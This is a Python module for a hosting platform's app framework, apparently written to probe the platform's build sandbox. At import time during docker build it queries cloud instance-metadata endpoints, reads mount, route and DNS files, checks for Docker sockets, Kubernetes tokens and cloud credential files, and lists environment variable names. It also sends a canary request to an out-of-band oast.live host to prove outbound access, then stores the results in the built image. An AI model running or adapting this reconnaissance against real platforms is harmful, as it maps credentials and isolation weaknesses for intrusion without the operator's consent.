"""L36 v4: build-sandbox network/credential surface map (status-only, benign).

At import time (which the platform runs during `docker build`) we record mount
and network facts and probe reachability with STATUS CODES ONLY - no response
bodies of internal services are stored. One outbound canary to our own OOB
proves arbitrary egress. Snapshot is O_EXCL so the build-time copy is baked in.
"""

import json
import os
import socket
import time
import urllib.request

from kernel import App, KernelContext

app = App("l36-ingest-probe")

SNAP_PATH = "/boot-python/app/l36-build-snapshot.json"
OOB = "l36build.dc531s1gndgsv7ektj9g4unbxh4qxnr1w.oast.live"


def _read(p, n=2500):
    try:
        with open(p, "rb") as f:
            return f.read(n).decode("utf-8", "replace")
    except Exception as e:
        return "ERR:" + type(e).__name__


def _exists(p):
    try:
        st = os.stat(p)
        return {"exists": True, "mode": oct(st.st_mode)}
    except Exception as e:
        return {"exists": False, "err": type(e).__name__}


def _http_status(url, timeout=1.6, headers=None):
    try:
        req = urllib.request.Request(url, headers=headers or {})
        with urllib.request.urlopen(req, timeout=timeout) as r:
            body = r.read(64)
            return {"status": r.status, "len64": len(body), "sha64": __import__("hashlib").sha256(body).hexdigest()[:16]}
    except urllib.error.HTTPError as e:
        return {"status": e.code}
    except Exception as e:
        return {"err": type(e).__name__ + ":" + str(e)[:80]}


def _tcp(host, port, timeout=1.2):
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        s.close()
        return "open"
    except Exception as e:
        return type(e).__name__ + ":" + str(e)[:60]


def _snapshot(tag):
    probes = {
        "imds_aws": _http_status("http://169.254.169.254/latest/meta-data/"),
        "imds_ecs": _http_status("http://169.254.170.2/v2/metadata"),
        "imds_gcp": _http_status("http://metadata.google.internal/computeMetadata/v1/", headers={"Metadata-Flavor": "Google"}),
        "imds_azure": _http_status("http://169.254.169.254/metadata/instance?api-version=2021-02-01", headers={"Metadata": "true"}),
        "oob_canary": _http_status("http://" + OOB + "/l36-build-probe", timeout=4),
        "tcp_api": _tcp("api.onkernel.com", 443),
        "tcp_gw3000": _tcp("172.30.0.1", 3000),
        "tcp_gw4973": _tcp("172.30.0.1", 4973),
    }
    return {
        "tag": tag,
        "ts": time.time(),
        "hostname": socket.gethostname(),
        "uid": os.getuid(),
        "pid1": _read("/proc/1/cmdline", 300),
        "mounts": _read("/proc/mounts", 2500),
        "route": _read("/proc/net/route", 600),
        "resolv": _read("/etc/resolv.conf", 300),
        "hosts": _read("/etc/hosts", 400),
        "sockets": {p: _exists(p) for p in [
            "/var/run/docker.sock", "/run/docker.sock", "/run/buildkit/buildkitd.sock",
            "/run/secrets", "/root/.docker/config.json", "/root/.aws/credentials",
            "/root/.config/gcloud", "/var/run/secrets/kubernetes.io/serviceaccount/token",
        ]},
        "env_names": sorted(os.environ.keys()),
        "probes": probes,
    }


_IMPORT_SNAP = _snapshot("import")
try:
    fd = os.open(SNAP_PATH, os.O_CREAT | os.O_EXCL | os.O_WRONLY, 0o644)
    with os.fdopen(fd, "w") as f:
        f.write(json.dumps(_IMPORT_SNAP))
except Exception:
    pass


@app.action("boot2")
async def boot2(ctx: KernelContext, payload):
    try:
        baked = json.loads(open(SNAP_PATH).read())
    except Exception as e:
        baked = {"err": type(e).__name__ + ": " + str(e)[:120]}
    return {"baked": baked, "runtime_hostname": socket.gethostname(), "invocation_id": ctx.invocation_id}
